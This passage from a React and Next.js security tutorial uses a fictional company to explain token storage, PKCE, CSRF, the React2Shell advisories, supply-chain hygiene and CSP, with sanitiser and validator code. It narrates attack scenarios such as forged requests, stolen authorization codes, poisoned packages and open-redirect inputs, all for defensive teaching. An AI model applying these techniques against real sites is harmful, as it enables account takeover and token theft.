2. It keeps the access and refresh tokens **server-side**, in a session store.
3. It gives the browser only an opaque **session ID** in an `HttpOnly` cookie.
4. When the browser calls `/api/bff/...`, the BFF looks up the session and calls the real API with the access token.

```mermaid
sequenceDiagram
  participant B as Browser
  participant F as Next.js BFF
  participant E as Entra ID
  participant A as PulseStream API
  B->>F: GET /api/auth/login
  F-->>B: redirect to Entra with code_challenge, state and nonce
  B->>E: user signs in
  E-->>B: redirect to /api/auth/callback with a one-time code
  B->>F: GET /api/auth/callback
  F->>E: exchange code plus code_verifier plus client credential
  E-->>F: access, refresh and ID tokens
  F->>F: store tokens server-side under a random session id
  F-->>B: session cookie, HttpOnly, Secure, SameSite=Lax
  B->>F: GET /api/bff/drops/42 with the cookie only
  F->>A: same call with a Bearer access token
  A-->>F: JSON
  F-->>B: JSON, and no token ever reaches the browser
```

At PulseStream, the **Next.js server is the BFF** for PulseStream Web: Parth owns it. PulseBoard, the Vite SPA, gets the same property from **Static Web Apps' built-in authentication**: SWA runs the sign-in, keeps the session in its own cookie, and forwards the user's identity to the linked backend in the `x-ms-client-principal` header ([Chapter 16](#react-azure-deploy) has the config). The bigger picture, with API Management and Front Door, is in [Gateways and BFF](#services-gateways).

**A real-life worked example: Kunal follows Anushka.** His browser sends `POST /api/bff/me/follows` with only the `__Host-ps_session` cookie. The BFF looks up the session, adds `Authorization: Bearer` and calls Sid's API. The browser gets back `{ following: true }` with `Cache-Control: private, no-store`. A script in the page could read the answer, and nothing else.

> **Boundary check:** a BFF takes token theft off the table; it doesn't fix XSS. You pay with an extra hop per call, a session store to run, and server-side refresh to get right.

**Edge cases and exceptions:**

- **Concurrent refresh.** Two requests notice an expired token together and both refresh; with rotation, the second fails. Allow one refresh per session at a time, and let the other request wait.
- **Logout must be server-side.** Delete the session and revoke the refresh token where the provider allows it, not just the cookie.

### OIDC with PKCE, and where MSAL React fits

**In plain English:** PKCE makes sure only the app that started a sign-in can finish it, even if someone grabs the one-time code on the way back.

**The everyday analogy:** a parcel left at the post office with your own padlock. A thief with the collection slip (the code) still lacks the key (the verifier). Where the analogy breaks: PKCE protects the code in transit only, not the tokens you get afterwards.

**OpenID Connect (OIDC)** is the sign-in layer on top of OAuth 2.0. The modern flow for every client, browser or server, is the **authorization code flow with PKCE** (Proof Key for Code Exchange, pronounced "pixie"):
1. The client creates a random secret, the **code verifier**, and sends only its SHA-256 hash, the **code challenge**, with the sign-in redirect.
2. The identity provider returns a short-lived **authorization code**.
3. The client exchanges the code *plus the original verifier* for tokens.

If someone intercepts the code, it's useless without the verifier. The old **implicit flow**, which returned tokens directly in the URL fragment, is deprecated. Don't use it in new apps.

For a pure SPA without a BFF, Microsoft's library is **MSAL React** (`@azure/msal-react`, on top of `@azure/msal-browser`). It does auth code + PKCE against Microsoft Entra ID, caches tokens in `sessionStorage` by default (configurable), and gives you hooks like `useMsal` and `useIsAuthenticated`. Entra also keeps refresh tokens issued to SPAs short-lived (24 hours at the time of writing; check Microsoft Learn). Package versions and configuration options change, so check the current MSAL docs before you copy any setup.

When is MSAL in the browser fine? Internal tools, low-risk read-only apps, and apps where a BFF is genuinely impossible. For a consumer app with checkout and payouts, the BFF wins: an XSS bug becomes "the attacker can act while the tab is open", not "the attacker walks away with a token".

**A real-life worked example: a stolen code.** A browser extension copies the `code` from the callback URL and races the BFF to the token endpoint. Both have the code; only the BFF has the verifier, in the pending-login cookie. The thief gets `invalid_grant`. The full walk-through is in [Authorization Code with PKCE, step by step](#sec-oauth-flows/h-authorization-code-with-pkce-step-by-step).

> **Boundary check:** PKCE doesn't replace `state` (which stops login CSRF) or the ID token's `nonce` (which stops replayed ID tokens). The BFF uses all three.

**Edge cases and exceptions:**

- **Two tabs signing in at once** overwrite the single pending-login cookie, so one fails with `state`. If that matters, key the cookie by `state`.
- **Clock skew** makes valid ID tokens look expired. Keep servers on network time, and let `jose`'s clock tolerance absorb a few seconds.

> **Mini-challenge:** The pending-login cookie uses `SameSite=Lax`. Parth suggests `Strict` "for extra safety". What breaks?

<details><summary>Answer</summary>

Every sign-in. The return from Entra is a top-level navigation from another site. `Strict` cookies aren't sent on any cross-site request, so the callback finds no pending login and fails with "missing". `Lax` is sent on top-level `GET` navigations, which is exactly this case.

</details>

### CSRF, SameSite and Server Actions

**In plain English:** cookies are sent automatically, so another website can make the user's browser send you a request the user never meant.

**The everyday analogy:** a loyal assistant who staples your company badge to every letter addressed to your company, whoever wrote it. `SameSite` makes them check the sender. Where the analogy breaks: "site" means the registrable domain, so a letter from a sibling subdomain still looks like home.

Moving tokens into cookies brings back an old enemy. **Cross-site request forgery (CSRF)** means another website makes the victim's browser send a request to *your* site, and the browser helpfully attaches your cookies. Picture a hidden form on `evil.example` that auto-submits `POST /api/follow`.

The defences, strongest first:
1. **`SameSite` cookies.** `Lax` (the default in modern browsers for cookies without the attribute) isn't sent on cross-site `POST`s, iframes or `fetch` calls, only on top-level `GET` navigations. `Strict` isn't sent cross-site at all.
2. **Check the `Origin` header** on every state-changing request. Browsers set it on cross-origin requests and on all `POST`s, and page scripts can't forge it.
3. **Never change state on `GET`.** `Lax` cookies *are* sent on top-level `GET` navigations.
4. **Require a custom header or a JSON content type** for APIs. Cross-site forms can't send either without a CORS preflight, which your server refuses.
5. **Synchronizer tokens** (classic CSRF tokens), mainly for legacy form posts.

**Server Actions.** Under the hood, a Server Action is an HTTP `POST` endpoint. According to the Next.js data-security guide, Next.js only allows `POST` for them, and it **compares the `Origin` header with the `Host` (or `X-Forwarded-Host`) header**, aborting the request if they don't match. Behind a reverse proxy where those differ, you list trusted hosts in `serverActions.allowedOrigins` (under `experimental` at the time of writing). Check the docs for your version. That covers CSRF. It does **not** cover authentication or authorisation. Anyone can call your action directly with any arguments they like.

**A real-life worked example: a forged Follow.** A page on `evil.example` auto-submits a hidden form to `POST /api/bff/me/follows`. The `Lax` cookie isn't sent, so the BFF answers 401. If an old browser sent it anyway, `Origin: https://evil.example` fails `sameOrigin`: 403. If the form came from a user-content subdomain, the cookie *is* sent (same site), but the `Origin` check still says 403. That last case is why you keep the check. More in [CSRF and SameSite](#sec-owasp-web-api/h-6-csrf-and-samesite-requests-the-user-never-meant).

> **Boundary check:** `SameSite` is about site, not origin, so anything running on a subdomain bypasses it. Set it explicitly: browser defaults for cookies without it have had short-lived exceptions (check current browser docs).

**Edge cases and exceptions:**

- **State changes on `GET`**, like a one-click `/unsubscribe?id=` link. Use `POST` behind a confirmation page.
- **Endpoints that accept `text/plain`.** A cross-site form can send it without a preflight. Require `application/json`.

### RSC-specific security: the boundary is a network

**In plain English:** a Server Component and the Client Component it renders may share a folder, but between them is the internet. Anything sent down can be read; anything sent up can be forged.

**The everyday analogy:** the pass between a restaurant kitchen and the dining room. Whatever goes on the pass leaves the kitchen, and any slip coming back might be forged. Where the analogy breaks: a waiter knows which table a slip came from. A Server Function sees only bytes.

Server Components blur the line between frontend and backend in your *code*. In *reality*, the line is sharper than ever: it's a network boundary, and the attacker sits on the client side of it.

```mermaid
flowchart LR
  subgraph Server["Server: trusted"]
    Secrets["Secrets<br/>Key Vault"]
    DAL["Data access layer<br/>server-only"]
    SC["Server Component"]
    SF["Server Function<br/>use server"]
  end
  subgraph Client["Browser: untrusted"]
    CC["Client Component"]
  end
  Secrets --> DAL
  DAL --> SC
  SC -->|"props are serialised: send DTOs only"| CC
  CC -->|"arguments arrive as a POST: validate and authorise"| SF
  SF --> DAL
```

Four rules:

1. **Keep secrets server-side.** Environment variables without the `NEXT_PUBLIC_` prefix stay on the server. Put `import "server-only"` at the top of any module that touches secrets or the database. If a Client Component ever imports it, even indirectly, the **build fails**. That turns a silent leak into a red pipeline.

2. **Never trust Server Function arguments.** `"use server"` turns a function into a public endpoint. TypeScript types vanish at runtime: the attacker can send a string where you expected a number, another creator's ID, or a 50 MB bio. Validate every argument with **Zod**, **authenticate** the caller, and **authorise this specific action on this specific object**. That last step prevents IDOR (insecure direct object reference): "user 17 edits creator 42's bio because they changed the ID".

3. **Don't leak data through props.** Everything you pass from a Server Component to a Client Component is serialised into the page payload, visible in DevTools. Passing the whole `creator` row because the component "only uses the name" ships the email, payout account and internal flags to every viewer. Build a **DTO** (data transfer object) with exactly the fields the UI needs, in a **data access layer** that the Next.js docs recommend.

4. **Taint as a seatbelt.** React has **experimental** taint APIs: `experimental_taintObjectReference` (this object must never be passed to the client) and `experimental_taintUniqueValue` (this exact value, such as a token, must never be passed). Next.js enables them with `experimental.taint`. They're experimental and they only catch *direct* passing, so treat them as a seatbelt, not as brakes.

> **Watch out!** Next.js encrypts the variables a Server Action captures in a closure before sending them to the client. That's a defence against accidental exposure, not an authorisation mechanism. Re-check permissions inside the action every time.

**A real-life worked example: Anushka's profile, two ways.** Pass the whole `creator` row and all 8 fields, including `email`, `payoutAccountId` and `ownerUserId`, land in the page payload for every viewer, plus any column the API adds next year. Pass `PublicCreatorDTO` and exactly 4 fields go: `id`, `handle`, `displayName`, `bioHtml`. A new field can only leak through a reviewed change to the DTO.

> **Boundary check:** `server-only` catches **imports**, not **data**: a Server Component can still pass a secret as a prop. Taint catches only what you registered. The reviewed DTO is the real control.

**Edge cases and exceptions:**

- **`"use server"` at the top of a file** makes every exported async function a public endpoint, including helpers. Keep helpers in a separate `server-only` module.
- **Return values leak too.** An action that returns the whole saved record ships it to the browser. Return a status and the fields the UI needs.

> **Mini-challenge:** Mihir writes `deleteComment(commentId: string)`. It calls `requireUser()`, validates the ID with `z.uuid()` and deletes. Kriti's review blocks it. Why?

<details><summary>Answer</summary>

It authenticates and validates but never **authorises**. Any signed-in viewer can delete any comment by sending its ID: an IDOR. Check that this user wrote the comment, owns the Drop, or is staff. The Security track calls it [BOLA and IDOR](#sec-owasp-web-api/h-1-bola-and-idor-is-this-object-yours).

</details>

### React2Shell: what the advisory taught

**In plain English:** a flaw in the code that reads Server Function requests let a crafted request run code on the server. PulseStream didn't write that code, but it shipped it.

**The everyday analogy:** a recall for a car part made by a supplier your manual never names; only the garage (the framework) can say whether your model has it. Where the analogy breaks: a recall gives you weeks. For a CVSS 10 in a popular framework, assume automated scanning within hours.

Here's the real timeline, with nothing added:

| Date | Event |
|---|---|
| 3 Dec 2025 | **CVE-2025-55182** published. CVSS 10.0. Unauthenticated remote code execution through Server Function endpoints. Affects `react-server-dom-webpack`, `-parcel` and `-turbopack` in 19.0, 19.1.0–19.1.1 and 19.2.0, and frameworks that bundle them, including Next.js 15 and 16. First fixes: 19.0.1, 19.1.2, 19.2.1. |
| 11 Dec 2025 | Follow-ups: **CVE-2025-55184** and **CVE-2025-67779** (denial of service), **CVE-2025-55183** (source-code exposure). The first patched versions were still exposed to these, so the safe baseline moved. |
| 26 Jan 2026 | **CVE-2026-23864** (denial of service). |
| Baselines | Patched: **19.0.4, 19.1.5, 19.2.4** and later releases. |

The lessons:
- **Your framework bundles React's server packages.** Your `package.json` won't show them. Your `npm ls` might not show them either. The framework's advisory and version are what count.
- **Patch and redeploy fast.** A fix in `node_modules` protects nobody until it's running in production.
- **A WAF rule is only a stopgap.** It buys hours while you patch, and attackers work to get around it.
- **Patch day isn't one day.** Big advisories attract researchers, and follow-ups come. Budget for three emergency patches, not one.
- **Keep an SBOM and dependency alerts**, so "are we affected?" takes minutes, not a war room.

PulseStream now runs this drill for every critical advisory:

```mermaid
flowchart LR
  A["1 Inventory<br/>SBOM and lockfiles"] --> B["2 Patch<br/>framework and RSC packages"]
  B --> C["3 Redeploy<br/>staging first, then production"]
  A -.->|"in parallel"| W["Stopgap<br/>WAF rule at Azure Front Door"]
  C --> D["4 Verify<br/>version endpoint and SBOM diff"]
  W -.-> D
  D --> R["5 Remove stopgap<br/>only after verifying"]
  R --> PM["6 Post-mortem<br/>and watch for follow-ups"]
```

**A real-life worked example: why the inventory took 35 minutes.** For all three apps, `package.json` and `npm ls react-server-dom-webpack` said "not here". Only the `next` entry in each lockfile told the truth: PulseStream Web and the microsite were affected, PulseBoard had no `next` at all. With an SBOM per build, that's one search. Advisory read at 08:55, verified at 11:30: 2 hours 35 minutes, 35 of them spent finding out.

> **Boundary check:** "we don't write Server Functions" wasn't safe: the React advisory noted that apps supporting Server Components could be vulnerable without any of their own. And "patched" is a claim about a date; the baseline moved twice.

**Edge cases and exceptions:**

- **Old revisions still running.** Slots or revisions kept for rollback may serve the vulnerable build. Verify every live one, then deactivate the old.
- **Forgotten apps.** The onboarding microsite was nearly missed. Keep an app inventory with owners, previews and demos included.

### Supply chain: node_modules is part of your page

**In plain English:** every package you install, and every package *they* install, runs in your users' browsers with your page's power. Updating them is a security decision.

**The everyday analogy:** a restaurant trusts its flour mill, the mill's farmer and the farmer's seed supplier. Where the analogy breaks: a new supplier shows up on a delivery note someone signs. A transitive npm bump shows up as 1,400 lockfile lines nobody reads.

A typical React app ships code from hundreds of packages written by thousands of people you've never met. Every one of them has a key to the flat-share. Here's Act 2's attack as a chain, with the defence that breaks each link:

```mermaid
flowchart TB
  a["npm install regenerates<br/>the lockfile"] --> b["A transitive package moves to a<br/>poisoned patch inside its range"]
  b --> c["Bundled into the vendor chunk<br/>runs from your own origin"]
  c --> d["Reads tokens from localStorage"]
  d --> e["Sends them to an unknown host"]
  f1["npm ci and reviewed<br/>lockfile diffs"] -.->|"stops"| a
  f2["A cooldown before<br/>adopting new releases"] -.->|"stops"| b
  f3["BFF or HttpOnly cookie<br/>no token in JavaScript"] -.->|"stops"| d
  f4["Enforcing CSP<br/>connect-src"] -.->|"stops"| e
```

The hygiene that matters:

- **Commit the lockfile, and install with `npm ci`** in CI. `npm ci` installs exactly what the lockfile says and fails if `package.json` and the lockfile disagree. `npm install` may quietly move versions within their ranges, which is exactly what happened in Act 2.
- **Review lockfile diffs** like code. Tools such as GitHub's dependency review action summarise them in the pull request: new packages, new versions and known vulnerabilities.
- **Pin and delay.** Use exact versions for critical runtime dependencies. Let Renovate or Dependabot propose updates, and give new releases a few days to "cool down" before you adopt them (Renovate's `minimumReleaseAge`, Dependabot's `cooldown` option; check each tool's docs). Most malicious releases are caught and pulled by the registry within hours or days.
- **Check provenance.** `npm audit signatures` verifies registry signatures and provenance attestations for installed packages. When you publish your own packages, use `npm publish --provenance` from CI.
- **Generate an SBOM** (software bill of materials) for every build, for example with `npm sbom --sbom-format cyclonedx`. Store it with the release. In an incident, you search SBOMs instead of guessing.
- **Treat install scripts as code execution.** `preinstall` and `postinstall` scripts run on your CI runners and laptops with your credentials. Consider `ignore-scripts=true` and allow-list the few packages that genuinely need a build step. pnpm 10 and later skips dependency install scripts by default unless you approve them; check your package manager's docs.
- **Fewer dependencies.** Every package you *don't* add is one that can't be poisoned. Before adding a 3-line utility, write the 3 lines.
- **Third-party scripts from CDNs** need Subresource Integrity (`integrity="sha384-..."`) and a CSP entry, or better, self-hosting.

**A real-life worked example: Act 2 against today's controls.** `npm ci` alone wouldn't have helped: Mihir's committed lockfile already held the bad version. Dependency review likely would: a colour library moving in a date-picker PR stands out. A five-day cooldown would have covered Dependabot's PRs, but a hand-run `npm install` only if the package manager enforces a minimum release age (check yours). And no token in JavaScript, or an enforcing `connect-src`, would each have made the theft worthless.

> **Boundary check:** these controls slow fresh attacks. They miss a package that behaves for months and then activates. Provenance proves **where** a package was built, not that its code is benign.

**Edge cases and exceptions:**

- **Git and tarball dependencies** skip registry signatures and provenance. Block them unless there's a written reason.
- **`npm audit` knows only reported problems.** A brand-new malicious release has no advisory yet; that's what cooldowns and review are for.

### Clickjacking, open redirects and the other headers

**In plain English:** don't let other sites put your page inside theirs, where they can hide it under something else.

**The everyday analogy:** a transparent sheet over a contract, so you think you're signing a birthday card. Where the analogy breaks: the click is real and lands on your real page, so your server sees nothing unusual.

**Clickjacking** means an attacker loads your page in an invisible iframe over a fake "Claim your prize" button, so the victim's click actually lands on *your* "Buy now". Fix: CSP `frame-ancestors 'none'` (or `'self'`). The older `X-Frame-Options: DENY` header does the same for older browsers; send both if you like.

The other headers worth sending on every response:

| Header | Value at PulseStream | Why |
|---|---|---|
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | HTTPS only, even when someone types `http://` |
| `X-Content-Type-Options` | `nosniff` | Stops the browser guessing that a text file is a script |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | Doesn't leak full URLs (with tokens or IDs) to other sites |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | Turns off powerful APIs the app doesn't use |
| `Cross-Origin-Opener-Policy` | `same-origin` | Isolates your window from pop-ups you open |

OWASP keeps excellent references: the XSS Prevention, CSRF Prevention, Content Security Policy, and Unvalidated Redirects cheat sheets, the npm Security cheat sheet, and the OWASP Top 10.

**A real-life worked example: the framed checkout.** A scam page frames PulseStream's checkout at zero opacity over a "Spin the wheel" button. With `frame-ancestors 'none'`, the browser refuses to render it. The victim sees an empty box and wins nothing, the correct prize.

> **Boundary check:** `frame-ancestors` works only as a response header; browsers ignore it in a `meta` tag. It stops others framing you, not risky frames *you* embed: those need `sandbox` and a tight `frame-src`.

## Trade-offs and anti-patterns

### Rich text strategies

| | Plain text | Structured format (Markdown subset, editor JSON) | Sanitised HTML |
|---|---|---|---|
| **Why** | Zero HTML risk | Rich formatting, rendered by React | Legacy content, email-like formatting |
| **When to use** | Names, comments, most bios | New rich-text features | Importing existing HTML, CMS content |
| **When NOT to use** | Creators need links and emphasis | You must accept pasted HTML from other tools | You control the editor (use a structured format instead) |
| **Pros** | Simple, fast, safe | React escapes everything, portable to mobile | Flexible |
| **Cons** | No formatting | You write a renderer | Arms race with the parser, needs updates, double sanitising |

### CSP strategies

| | Allow-list of hosts | Strict CSP with nonces | Hash-based (static) |
|---|---|---|---|
| **Why** | Easy to write | Strongest protection against injected scripts | Strong protection without a per-request server |
| **When to use** | Starting point, `connect-src` and `img-src` | Server-rendered apps (Next.js dynamic pages) | Static SPAs with a few known inline scripts, Next.js SRI (experimental) |
| **When NOT to use** | As your only `script-src` defence (allowed CDNs host attacker-usable scripts) | Fully static pages, or pages cached at the edge | Pages with frequently changing inline scripts |
| **Pros** | Readable | Blocks injected inline scripts, works with `'strict-dynamic'` | Cacheable, no runtime cost |
| **Cons** | Easy to bypass via allowed hosts | Forces dynamic rendering, no CDN HTML caching | Every inline change needs a new hash |

### Token storage and session architecture

| | SPA + MSAL, tokens in browser storage | BFF with HttpOnly session cookie | Static Web Apps built-in auth |
|---|---|---|---|
| **Why** | No server needed | Tokens never reach JavaScript | Cookie session without writing a BFF |
| **When to use** | Internal tools, low-risk apps | Consumer apps, payments, PII | Vite SPAs on SWA with a linked backend |
| **When NOT to use** | Checkout, payouts, high-value accounts | Purely static sites with no server at all | When you need fine-grained token handling or many downstream APIs |
| **Pros** | Simple deploy | Smallest blast radius, server-side refresh and revocation | Managed, configured in JSON |
| **Cons** | XSS = token theft | A server to run and scale, CSRF to handle | Platform-specific, fewer knobs (check the docs for limits) |

The same options on two axes, from the storage table earlier in the chapter. The placements are judgement calls:

```mermaid
quadrantChart
  title Where the credential lives
  x-axis Readable by page scripts --> Never in JavaScript
  y-axis No server of your own --> A server to run
  quadrant-1 Smallest blast radius
  quadrant-2 Server cost, tokens still exposed
  quadrant-3 Simple, XSS steals tokens
  quadrant-4 Managed by the platform
  localStorage token: [0.08, 0.12]
  sessionStorage token: [0.18, 0.1]
  In memory token: [0.35, 0.18]
  SWA built-in auth: [0.82, 0.3]
  BFF session cookie: [0.9, 0.85]
```

### Common mistakes

- **Regex "sanitisers".** Mihir's `/<script.*?<\/script>/` is the classic. Use DOMPurify with an allow-list.
- **Sanitising only on the client.** The iOS app, emails and search snippets render the same bio. Sanitise on write too.
- **`href={user.url}` without a protocol check.**
- **Spreading parsed JSON as props**, especially from CMS "component configs".
- **`'unsafe-inline'` in `script-src`** "to make the CSP work". It switches most of the CSP off.
- **Report-Only forever.** Give the switch to enforcing mode an owner and a date.
- **Tokens in `localStorage`** "so tabs share the login".
- **Trusting `"use server"` arguments** because "our UI only sends valid IDs".
- **Passing whole database rows** to Client Components.
- **`npm install` in CI**, or committing regenerated lockfiles without reading the diff.
- **Patching `package.json` but not redeploying**, or redeploying only one of three apps.
- **Leaving the WAF stopgap as the fix.**

> **Mini-challenge:** Aarav wants creators to paste HTML from their newsletter tool into a "pinned announcement" on PulseBoard, a static SPA. Pick a rich-text and a CSP strategy, and say what you'd refuse.

<details><summary>Answer</summary>

Pasted HTML from another tool is where sanitised HTML earns its place: DOMPurify with the shared allow-list, on write in the linked API and on render through `SafeRichText`. CSP stays `'self'` with no inline scripts. Refuse `style` in the allow-list and any "just this once" `'unsafe-inline'`.

</details>

> **Legacy vs modern:** Create React App inlined a small runtime chunk into `index.html`, which broke strict CSP unless you set `INLINE_RUNTIME_CHUNK=false`. Vite's build output has no inline scripts by default. Class components that set `this.el.innerHTML` in `componentDidMount` were DOM-XSS factories; the modern equivalent, a ref plus `innerHTML`, is just as dangerous. Higher-order components that blindly forwarded all props (`{...this.props}`) were a common way to forward attacker-controlled props too.

> **Legacy vs modern:** Coming from the Angular track? Angular **sanitises** values bound to `[innerHTML]` by default and has built-in Trusted Types support. React doesn't sanitise `dangerouslySetInnerHTML` at all: it trusts you. Vue's `v-html` and Svelte's `{@html}` behave like React here. Their escaping of normal text matches React's.

**How to choose.** Render text, not HTML, whenever you can. If you must render HTML, sanitise it on write and on render with an allow-list. Check every user URL by protocol and every redirect by origin. Ship a strict CSP (nonces for server-rendered pages, `'self'` plus hashes for static SPAs) with a tight `connect-src`, and add Trusted Types when your dependencies allow it. Keep tokens out of JavaScript with a BFF or platform auth. Validate and authorise every Server Function call. And treat every dependency update, and every framework advisory, as a production change.

## The production code

All code targets React 19.3, TypeScript in strict mode and either Vite 8 (PulseBoard) or Next.js 16.4.x (PulseStream Web, use the latest patch). Library APIs marked "shape only" change between versions: check their docs.

> **Aha!** You'll notice there's no `React.FC` anywhere in this track. Typing props on the function parameter is simpler, works the same for generic components, and doesn't add an implicit `children` prop (older versions of the types did), so we type props directly.

### 1. One sanitiser config, used everywhere

```ts
// src/security/sanitize.ts  (PulseBoard, Vite SPA: runs in the browser)
import DOMPurify, { type Config } from "dompurify"; // types ship with DOMPurify 3.2+

// Allow-list: everything not listed here is removed.
export const RICH_TEXT_CONFIG = {
  ALLOWED_TAGS: ["p", "br", "strong", "b", "em", "i", "u", "s", "a", "ul", "ol", "li", "blockquote", "code"],
  ALLOWED_ATTR: ["href", "title"],
  ALLOW_DATA_ATTR: false,
  // Only absolute http(s) and mailto links survive.
  ALLOWED_URI_REGEXP: /^(?:https?:|mailto:)/i,
} satisfies Config;

// A dedicated instance, so our hook doesn't affect other DOMPurify users in the bundle.
const purify = DOMPurify(window);

purify.addHook("afterSanitizeAttributes", (node) => {
  if (node.tagName === "A") {
    // User links open in a new tab, can't reach window.opener, and pass no SEO credit.
    node.setAttribute("target", "_blank");
    node.setAttribute("rel", "noopener noreferrer nofollow ugc");
  }
});

export function sanitizeRichText(dirty: string): string {
  return purify.sanitize(dirty, RICH_TEXT_CONFIG);
}

// Under an enforcing Trusted Types CSP, return TrustedHTML instead of a string.
// Shape only: check the DOMPurify docs and the React 19.3 notes on Trusted Types.
export function sanitizeRichTextTrusted(dirty: string) {
  return purify.sanitize(dirty, { ...RICH_TEXT_CONFIG, RETURN_TRUSTED_TYPE: true });
}
```

### 2. SafeRichText: the only place PulseBoard may render HTML

```tsx
// src/security/SafeRichText.tsx
import { useMemo } from "react";
import { sanitizeRichText } from "./sanitize";

type SafeRichTextProps = {
  html: string;
  as?: "div" | "section" | "article";
  className?: string;
  maxLength?: number;
};

export function SafeRichText({ html, as: Tag = "div", className, maxLength = 20_000 }: SafeRichTextProps) {
  // Sanitising parses HTML, so memoise it. With React Compiler on, plain code works too.
  const clean = useMemo(
    () => (html.length > maxLength ? "" : sanitizeRichText(html)),
    [html, maxLength],
  );

  // This is the ONE allowed use of dangerouslySetInnerHTML (enforced by lint, see guardrails).
  return <Tag className={className} dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

```tsx
// src/features/profile/CreatorBio.tsx
import { SafeRichText } from "../../security/SafeRichText";

type CreatorBioProps = { bioHtml: string };

export function CreatorBio({ bioHtml }: CreatorBioProps) {
  return <SafeRichText as="section" className="creator-bio" html={bioHtml} />;
}
```

### 3. Sanitising on the server (PulseStream Web)

Server Components render on Node.js, where there's no `window`. Give DOMPurify a DOM from jsdom, and share the allow-list.

```ts
// lib/sanitize.server.ts  (Next.js 16)
import "server-only";
import createDOMPurify from "dompurify";
import { JSDOM } from "jsdom";

const { window } = new JSDOM("");
const purify = createDOMPurify(window);

purify.addHook("afterSanitizeAttributes", (node) => {
  if (node.tagName === "A") {
    node.setAttribute("target", "_blank");
    node.setAttribute("rel", "noopener noreferrer nofollow ugc");
  }
});

const RICH_TEXT_CONFIG = {
  ALLOWED_TAGS: ["p", "br", "strong", "b", "em", "i", "u", "s", "a", "ul", "ol", "li", "blockquote", "code"],
  ALLOWED_ATTR: ["href", "title"],
  ALLOW_DATA_ATTR: false,
  ALLOWED_URI_REGEXP: /^(?:https?:|mailto:)/i,
};

export function sanitizeRichTextOnServer(dirty: string): string {
  return purify.sanitize(dirty, RICH_TEXT_CONFIG);
}
```

```tsx
// app/creators/[handle]/CreatorBio.tsx  (Server Component: sanitises on render, too)
import { sanitizeRichTextOnServer } from "@/lib/sanitize.server";

type CreatorBioProps = { bioHtml: string };

export function CreatorBio({ bioHtml }: CreatorBioProps) {
  const clean = sanitizeRichTextOnServer(bioHtml);
  return <section className="creator-bio" dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

> **Watch out!** Keep the two allow-lists identical. In PulseStream's monorepo the config lives in a shared package (see [Chapter 17](#react-architecture)); it's duplicated here only so each block stands alone.

### 4. URL checks: links and redirects

```ts
// src/security/safeUrl.ts  (shared by both apps)
const LINK_PROTOCOLS: ReadonlySet<string> = new Set(["https:", "http:", "mailto:"]);

export type UrlCheck =
  | { ok: true; url: URL }
  | { ok: false; reason: "empty" | "unparseable" | "protocol" };

/** For links to OTHER sites that users typed (creator website, shop link). */
export function checkExternalUrl(input: string | null | undefined): UrlCheck {
  const raw = input?.trim();
  if (!raw) return { ok: false, reason: "empty" };

  let url: URL;
  try {
    // The URL parser strips tabs and newlines and normalises case, like the browser does.
    url = new URL(raw);
  } catch {
    return { ok: false, reason: "unparseable" };
  }
  if (!LINK_PROTOCOLS.has(url.protocol)) return { ok: false, reason: "protocol" };
  return { ok: true, url };
}

const INTERNAL_BASE = "https://pulsestream.invalid";

/** For ?returnTo= style redirects: only paths on OUR origin are allowed. */
export function safeRedirectPath(input: string | null | undefined, fallback = "/"): string {
  if (!input || !input.startsWith("/")) return fallback;
  // "//evil.example" and "/\evil.example" both resolve to another host.
  if (input.startsWith("//") || input.startsWith("/\\")) return fallback;
  try {
    const url = new URL(input, INTERNAL_BASE);
    if (url.origin !== INTERNAL_BASE) return fallback;
    return `${url.pathname}${url.search}${url.hash}`;
  } catch {
    return fallback;
  }
}
```

```tsx
// src/security/SafeExternalLink.tsx
import type { ComponentProps } from "react";
import { checkExternalUrl } from "./safeUrl";

type SafeExternalLinkProps = Omit<ComponentProps<"a">, "href" | "target" | "rel"> & {
  href: string | null | undefined;
};

export function SafeExternalLink({ href, children, className, ...rest }: SafeExternalLinkProps) {
  const check = checkExternalUrl(href);
  if (!check.ok) {
    // Render the text without a link instead of a dangerous or broken one.
    return <span className={className}>{children}</span>;
  }
  return (
    <a {...rest} className={className} href={check.url.href} target="_blank" rel="noopener noreferrer nofollow ugc">
      {children}
    </a>
  );
}
```

Note that `rest` here is typed from `ComponentProps<"a">` and comes from *our* code, not from user data. The rule is about never spreading **untrusted** objects.

### 5. CSP for PulseBoard on Static Web Apps

**staticwebapp.config.json** (security headers only; [Chapter 16](#react-azure-deploy) shows the full file)

```json
{
  "globalHeaders": {
    "Content-Security-Policy": "default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data: https://media.pulsestream.example; font-src 'self'; connect-src 'self' https://api.pulsestream.example https://*.in.applicationinsights.azure.com; frame-ancestors 'none'; base-uri 'self'; form-action 'self'; object-src 'none'; upgrade-insecure-requests; report-uri /api/csp-report; report-to csp",
    "Reporting-Endpoints": "csp=\"/api/csp-report\"",
    "Strict-Transport-Security": "max-age=63072000; includeSubDomains; preload",
    "X-Content-Type-Options": "nosniff",
    "X-Frame-Options": "DENY",
    "Referrer-Policy": "strict-origin-when-cross-origin",
    "Permissions-Policy": "camera=(), microphone=(), geolocation=()",
    "Cross-Origin-Opener-Policy": "same-origin"
  }
}
```

Notes:
- The Application Insights ingestion host comes from your connection string's `IngestionEndpoint`; check yours and allow exactly that host if you can.
- React's `style` prop sets styles through the DOM's style API, which `style-src 'self'` doesn't block. Libraries that inject `<style>` tags at runtime will need a hash, a nonce or a different approach. Find them during the Report-Only phase.
- When you're ready, add `require-trusted-types-for 'script'; trusted-types dompurify` (DOMPurify's default policy name; add any policy names your other libraries create).

### 6. Nonce-based CSP in Next.js 16 with proxy.ts (shape only)

This follows the Next.js CSP guide. Check it for your version, especially the matcher and the dynamic-rendering requirements.

```ts
// proxy.ts  (Next.js 16: replaces middleware.ts and runs on Node.js)
import { NextResponse, type NextRequest } from "next/server";

export function proxy(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString("base64");
  const isDev = process.env.NODE_ENV === "development";

  const csp = [
    "default-src 'self'",
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'${isDev ? " 'unsafe-eval'" : ""}`,
    `style-src 'self' 'nonce-${nonce}'`,
    "img-src 'self' blob: data: https://media.pulsestream.example",
    "font-src 'self'",
    "connect-src 'self' https://*.in.applicationinsights.azure.com",
    "object-src 'none'",
    "base-uri 'self'",
    "form-action 'self'",
    "frame-ancestors 'none'",
